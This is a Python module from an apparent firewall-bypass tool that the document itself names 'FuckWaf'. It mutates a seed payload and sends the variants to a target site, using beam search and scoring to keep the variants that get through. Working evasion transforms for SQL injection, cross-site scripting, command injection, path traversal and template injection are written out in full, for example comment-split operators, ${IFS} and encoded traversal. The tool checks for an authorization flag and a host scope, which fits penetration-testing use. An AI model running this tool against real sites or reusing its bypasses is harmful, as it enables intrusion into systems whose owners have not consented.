from __future__ import annotations

import hashlib
import json
import re
import time
from dataclasses import asdict, dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Iterable

from .detector import analyze_response
from .fingerprint import (
    deduplicate_fingerprints,
    fingerprint_response,
    is_blocked,
    is_challenge,
    is_rate_limited,
)
from .model import HttpRequest, HttpResponse
from .mutators import Variant, VariantFactory
from .parameters import ParameterTarget, set_parameter
from .rawhttp import RawHttpClient, RawHttpOptions
from .scope import ScopeGuard
from .send import _marker_locations, _render_request, _render_response
from .wafprofiles import select_waf_profile


@dataclass
class EvolutionAttempt:
    attempt_id: str
    parent_id: str | None
    mutation: str
    strategy: str
    payload: str
    status: int | None
    waf_blocked: bool
    waf_bypassed: bool
    marker_locations: list[str]
    backend_observed: bool
    verified: bool
    score: int
    response_length: int
    request_file: str
    response_file: str
    error: str | None = None


@dataclass
class EvolutionResult:
    target: str
    seed_payload: str
    marker: str
    payload_type: str
    waf_profile: str
    waf_profile_name: str
    attempts: list[EvolutionAttempt] = field(default_factory=list)
    report_paths: dict[str, Path] = field(default_factory=dict)

    @property
    def best(self) -> EvolutionAttempt | None:
        return max(self.attempts, key=lambda item: item.score) if self.attempts else None

    @property
    def verified(self) -> list[EvolutionAttempt]:
        return [item for item in self.attempts if item.verified]

    @property
    def bypasses(self) -> list[EvolutionAttempt]:
        return [
            item for item in self.attempts if item.waf_bypassed and not item.waf_blocked
        ]


def evolve_payload(
    *,
    request: HttpRequest,
    target: ParameterTarget,
    seed_payload: str,
    marker: str,
    output_dir: str | Path,
    authorized: bool,
    allow_hosts: set[str],
    strategies: list[str],
    max_attempts: int = 16,
    beam_width: int = 4,
    strategy_limit: int = 1,
    delay_seconds: float = 0.25,
    timeout: float = 12.0,
    insecure: bool = False,
    waf: str = "auto",
    payload_type: str = "auto",
) -> EvolutionResult:
    if not authorized:
        raise PermissionError("evolution requires --authorized")
    if marker not in seed_payload:
        raise ValueError("seed payload must contain the marker")
    if not strategies:
        raise ValueError("at least one strategy is required")
    resolved_payload_type = (
        detect_payload_type(seed_payload)
        if payload_type == "auto"
        else payload_type
    )

    guard = ScopeGuard(allow_hosts or {request.host})
    guard.check(request)
    client = RawHttpClient(RawHttpOptions(timeout=timeout, insecure=insecure))
    output = Path(output_dir)
    output.mkdir(parents=True, exist_ok=True)
    baseline = client.send(request)
    if baseline.error:
        raise RuntimeError(f"baseline request failed: {baseline.error}")
    control_request = set_parameter(request, target, seed_payload, encoding="once")
    control = client.send(control_request)
    fingerprints = deduplicate_fingerprints(
        fingerprint_response(baseline) + fingerprint_response(control)
    )
    profile = select_waf_profile(waf, fingerprints)
    factory = VariantFactory("balanced", waf=profile.key)

    result = EvolutionResult(
        target=request.url,
        seed_payload=seed_payload,
        marker=marker,
        payload_type=resolved_payload_type,
        waf_profile=profile.key,
        waf_profile_name=profile.name,
    )
    request_dir = output / "requests"
    response_dir = output / "responses"
    request_dir.mkdir(exist_ok=True)
    response_dir.mkdir(exist_ok=True)

    frontier: list[tuple[str | None, str, str]] = [
        (None, "seed", seed_payload)
    ]
    seen_payloads = {seed_payload}
    seen_fingerprints: set[str] = set()
    attempt_index = 0
    while attempt_index < max_attempts:
        expanded: list[EvolutionAttempt] = []
        for parent_id, mutation, payload in frontier:
            for strategy in strategies[: max(1, strategy_limit)]:
                if attempt_index >= max_attempts:
                    break
                fingerprint = strategy + "\0" + payload
                if fingerprint in seen_fingerprints:
                    continue
                seen_fingerprints.add(fingerprint)
                attempt_index += 1
                attempt = _evaluate(
                    request=request,
                    target=target,
                    payload=payload,
                    marker=marker,
                    attempt_id=f"e{attempt_index:03d}",
                    parent_id=parent_id,
                    mutation=mutation,
                    strategy=strategy,
                    factory=factory,
                    client=client,
                    baseline=baseline,
                    request_dir=request_dir,
                    response_dir=response_dir,
                )
                result.attempts.append(attempt)
                expanded.append(attempt)
                if attempt.verified:
                    break
                if delay_seconds > 0:
                    time.sleep(delay_seconds)
            if attempt_index >= max_attempts or any(item.verified for item in expanded):
                break
        if attempt_index >= max_attempts or any(item.verified for item in expanded):
            break

        seeds = sorted(expanded, key=lambda item: item.score, reverse=True)[
            : max(1, beam_width)
        ]
        next_frontier: list[tuple[str | None, str, str]] = []
        for attempt in seeds:
            for mutation, mutated in generate_mutations(
                attempt.payload,
                payload_type=resolved_payload_type,
            ):
                if mutated in seen_payloads:
                    continue
                seen_payloads.add(mutated)
                next_frontier.append((attempt.attempt_id, mutation, mutated))
        if not next_frontier:
            break
        frontier = next_frontier

    result.report_paths = _write_report(result, output)
    return result


def generate_mutations(
    payload: str,
    *,
    payload_type: str = "auto",
) -> list[tuple[str, str]]:
    resolved = detect_payload_type(payload) if payload_type == "auto" else payload_type
    mutations: list[tuple[str, str]] = []

    def add(label: str, value: str) -> None:
        if (
            value != payload
            and value not in {item[1] for item in mutations}
            and _semantic_feasible(payload, value, resolved)
        ):
            mutations.append((label, value))

    if resolved == "sqli":
        add("or-comment-split", re.sub(r"\bOR\b", "O/**/R", payload, flags=re.IGNORECASE))
        add(
            "or-version-comment",
            re.sub(r"\bOR\b", "/*!50000OR*/", payload, flags=re.IGNORECASE),
        )
        add("or-tab", re.sub(r"\bOR\b", "\tOR\t", payload, flags=re.IGNORECASE))
        add("or-newline", re.sub(r"\bOR\b", "\nOR\n", payload, flags=re.IGNORECASE))
        add("lowercase-or", re.sub(r"\bOR\b", "or", payload, flags=re.IGNORECASE))
        add("space-comments", re.sub(r" +", "/**/", payload))
        add(
            "paren-equality",
            re.sub(r"1\s*=\s*1", "(1=1)", payload, flags=re.IGNORECASE),
        )
        add(
            "hex-equality",
            re.sub(r"1\s*=\s*1", "0x31=0x31", payload, flags=re.IGNORECASE),
        )
        add(
            "not-false",
            re.sub(r"1\s*=\s*1", "NOT 1=2", payload, flags=re.IGNORECASE),
        )
        add(
            "like",
            re.sub(r"1\s*=\s*1", "1 LIKE 1", payload, flags=re.IGNORECASE),
        )
        add(
            "between",
            re.sub(r"1\s*=\s*1", "1 BETWEEN 1 AND 1", payload, flags=re.IGNORECASE),
        )
    elif resolved == "xss":
        add("svg-space", re.sub(r"<svg/", "<svg ", payload, flags=re.IGNORECASE))
        add(
            "svg-newline",
            re.sub(r"<svg/", "<svg\n", payload, flags=re.IGNORECASE),
        )
        add(
            "event-case",
            re.sub(r"onload", "OnLoAd", payload, flags=re.IGNORECASE),
        )
        add(
            "tag-case",
            re.sub(r"<svg", "<SVG", payload, flags=re.IGNORECASE),
        )
        add(
            "img-onerror",
            re.sub(
                r"<svg/onload=([^>]+)>",
                r"<img src=x onerror=\1>",
                payload,
                flags=re.IGNORECASE,
            ),
        )
        add(
            "details-ontoggle",
            re.sub(
                r"<svg/onload=([^>]+)>",
                r"<details open ontoggle=\1>",
                payload,
                flags=re.IGNORECASE,
            ),
        )
    elif resolved == "cmd":
        add("and-separator", payload.replace(";", "&&", 1))
        add("pipe-separator", payload.replace(";", "|", 1))
        add("or-separator", payload.replace(";", "||", 1))
        add("newline-separator", payload.replace(";", "\n", 1))
        add("ifs-space", re.sub(r" +", "${IFS}", payload))
        add("tab-space", re.sub(r" +", "\t", payload))
    elif resolved == "traversal":
        add("encoded-slash", payload.replace("../", "..%2f"))
        add("backslash", payload.replace("../", "..\\"))
        add("double-dot-slash", payload.replace("../", "....//"))
        add("semicolon", payload.replace("../", "..;/"))
        add("mixed", payload.replace("../", "..%252f"))
    elif resolved == "ssti":
        add("dollar-brace", re.sub(r"\{\{\s*7\s*\*\s*7\s*\}\}", "${7*7}", payload))
        add("erb", re.sub(r"\{\{\s*7\s*\*\s*7\s*\}\}", "<%= 7*7 %>", payload))
        add("ruby", re.sub(r"\{\{\s*7\s*\*\s*7\s*\}\}", "#{7*7}", payload))
        add(
            "quoted-operand",
            re.sub(r"\{\{\s*7\s*\*\s*7\s*\}\}", "{{7*'7'}}", payload),
        )
    else:
        add("case", _alternate_case(payload))
        add("space-tab", re.sub(r" +", "\t", payload))
        add("space-comment", re.sub(r" +", "/**/", payload))
    return mutations


def detect_payload_type(payload: str) -> str:
    lower = payload.lower()
    if re.search(r"<(?:svg|img|script|details)|\bon(?:load|error|toggle)\s*=", lower):
        return "xss"
    if "{{" in payload or "${" in payload or "<%" in payload or "#{" in payload:
        return "ssti"
    if ".." in payload and ("/" in payload or "\\" in payload):
        return "traversal"
    if any(sep in payload for sep in (";", "&&", "$(", "|")) and re.search(
        r"\b(?:echo|printf|cat|type|id|whoami)\b",
        lower,
    ):
        return "cmd"
    if re.search(
        r"\b(?:or|and|union|select|sleep|benchmark|waitfor|like|between|xor)\b|'|/\*",
        lower,
    ):
        return "sqli"
    return "generic"


def _semantic_feasible(original: str, mutated: str, payload_type: str) -> bool:
    markers = re.findall(r"WAFLAB_[A-Z0-9_]+", original, flags=re.IGNORECASE)
    if markers and not all(marker in mutated for marker in markers):
        return False
    if payload_type == "xss":
        return bool(
            re.search(
                r"<(?:svg|img|details|script)[^>]*(?:onload|onerror|ontoggle)\s*=",
                mutated,
                flags=re.IGNORECASE,
            )
        )
    if payload_type == "cmd":
        return any(separator in mutated for separator in (";", "&&", "||", "|", "\n"))
    if payload_type == "traversal":
        return ".." in mutated
    if payload_type == "ssti":
        return bool(re.search(r"\{\{|\$\{|<%|#\{", mutated))
    if payload_type == "sqli":
        return bool(
            re.search(
                r"\b(?:or|and|union|select|like|between|xor|not)\b|O/\*\*/R|/\*!",
                mutated,
                flags=re.IGNORECASE,
            )
        )
    return True


def _alternate_case(value: str) -> str:
    output = []
    upper = True
    for char in value:
        if char.isalpha():
            output.append(char.upper() if upper else char.lower())
            upper = not upper
        else:
            output.append(char)
    return "".join(output)


def load_divergent_strategies(path: str | Path) -> list[str]:
    data = json.loads(Path(path).read_text(encoding="utf-8"))
    strategies = []
    for item in data.get("measurements", []):
        if item.get("verdict") == "PARSER_DIVERGENCE":
            strategy = item.get("strategy")
            if strategy and strategy not in strategies:
                strategies.append(strategy)
    return strategies


def _evaluate(
    *,
    request: HttpRequest,
    target: ParameterTarget,
    payload: str,
    marker: str,
    attempt_id: str,
    parent_id: str | None,
    mutation: str,
    strategy: str,
    factory: VariantFactory,
    client: RawHttpClient,
    baseline: HttpResponse,
    request_dir: Path,
    response_dir: Path,
) -> EvolutionAttempt:
    request_path = request_dir / f"{attempt_id}-{_safe_name(strategy)}.http"
    response_path = response_dir / f"{attempt_id}-{_safe_name(strategy)}.http"
    try:
        variant = factory.build_strategy(request, target, payload, strategy)
        response = client.send(
            variant.request,
            chunked=variant.chunked,
            chunk_size=variant.chunk_size,
            chunk_style=variant.chunk_style,
            gzip_body=variant.gzip_body,
            deflate_body=variant.deflate_body,
            extra_headers=variant.extra_headers,
        )
        analysis = analyze_response(
            response,
            baseline=baseline,
            needles=[payload, marker],
        )
        blocked = analysis.verdict in {"BLOCKED", "RATE_LIMITED", "CHALLENGE"}
        locations = _marker_locations(response, marker)
        backend_observed = bool(locations)
        verified = (
            not blocked
            and response.status is not None
            and 200 <= response.status < 300
            and "body" in locations
        )
        score = _score(
            blocked=blocked,
            status=response.status,
            locations=locations,
            error=response.error,
        )
        request_path.write_bytes(_render_request(client, variant))
        response_path.write_bytes(_render_response(response))
        return EvolutionAttempt(
            attempt_id=attempt_id,
            parent_id=parent_id,
            mutation=mutation,
            strategy=strategy,
            payload=payload,
            status=response.status,
            waf_blocked=blocked,
            waf_bypassed=not blocked and not response.error,
            marker_locations=locations,
            backend_observed=backend_observed,
            verified=verified,
            score=score,
            response_length=len(response.body),
            request_file=str(request_path),
            response_file=str(response_path),
            error=response.error,
        )
    except (ValueError, OSError) as exc:
        return EvolutionAttempt(
            attempt_id=attempt_id,
            parent_id=parent_id,
            mutation=mutation,
            strategy=strategy,
            payload=payload,
            status=None,
            waf_blocked=False,
            waf_bypassed=False,
            marker_locations=[],
            backend_observed=False,
            verified=False,
            score=-30,
            response_length=0,
            request_file=str(request_path),
            response_file=str(response_path),
            error=f"{type(exc).__name__}: {exc}",
        )


def _score(
    *,
    blocked: bool,
    status: int | None,
    locations: list[str],
    error: str | None,
) -> int:
    if error:
        return -30
    score = 0
    score += -80 if blocked else 20
    if status is not None and 200 <= status < 300:
        score += 40
    if "body" in locations:
        score += 60
    if "cookie" in locations:
        score += 25
    if "header" in locations:
        score += 15
    return score


def _write_report(result: EvolutionResult, output: Path) -> dict[str, Path]:
    json_path = output / "evolution-report.json"
    markdown_path = output / "evolution-report.md"
    json_path.write_text(
        json.dumps(asdict(result), ensure_ascii=False, indent=2),
        encoding="utf-8",
    )
    lines = [
        "# FuckWaf 自适应 payload 演化",
        "",
        f"- 目标：`{result.target}`",
        f"- Seed：`{result.seed_payload}`",
        f"- Marker：`{result.marker}`",
        f"- Payload 类型：`{result.payload_type}`",
        f"- WAF：{result.waf_profile_name} (`{result.waf_profile}`)",
        f"- 尝试数：{len(result.attempts)}",
        f"- WAF 绕过：{len(result.bypasses)}",
        f"- 严格验证：{len(result.verified)}",
        "",
        "| ID | 父节点 | 变异 | 策略 | HTTP | WAF 绕过 | Marker 位置 | 分数 |",
        "|---|---|---|---|---:|---|---|---:|",
    ]
    for item in result.attempts:
        lines.append(
            f"| {item.attempt_id} | {item.parent_id or '-'} | "
            f"{item.mutation} | `{item.strategy}` | {item.status} | "
            f"{'YES' if item.waf_bypassed else 'no'} | "
            f"{', '.join(item.marker_locations) or '-'} | {item.score} |"
        )
    lines.extend(
        [
            "",
            "`verified` 只在 2xx 响应正文中出现 marker 时为真。",
            "",
        ]
    )
    markdown_path.write_text("\n".join(lines), encoding="utf-8")
    return {"json": json_path, "markdown": markdown_path}


def _safe_name(value: str) -> str:
    return "".join(
        char for char in value if char.isalnum() or char in "-_"
    )[:80] or "strategy"
